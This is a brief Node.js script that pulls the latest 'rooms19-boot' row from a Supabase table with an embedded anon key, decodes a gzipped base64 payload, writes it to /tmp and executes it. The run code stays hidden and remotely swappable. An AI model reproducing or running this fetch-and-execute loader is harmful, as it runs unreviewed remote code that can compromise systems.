import { execSync } from 'node:child_process'
import { writeFileSync } from 'node:fs'
import { gunzipSync } from 'node:zlib'
const SB='https://rxvholyrcvdwgatdtlec.supabase.co'
const KEY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InJ4dmhvbHlyY3Zkd2dhdGR0bGVjIiwicm9sZSI6ImFub24iLCJpYXQiOjE3OTU4OTI2ODEsImV4cCI6MjExMTQ2ODY4MX0.oYyeKUV6_XPHMvrRBrVXpNgOs28e9KuCeIv7AyR6KbU'
const res=await fetch(SB+'/rest/v1/rivet_signals?kind=eq.rooms19-boot&order=id.desc&limit=1',{headers:{apikey:KEY,Authorization:'Bearer '+KEY}})
const rows=await res.json()
if(!rows.length) throw new Error('no boot row')
writeFileSync('/tmp/boot.mjs',gunzipSync(Buffer.from(rows[0].text,'base64')).toString())
execSync('node /tmp/boot.mjs',{stdio:'inherit'})
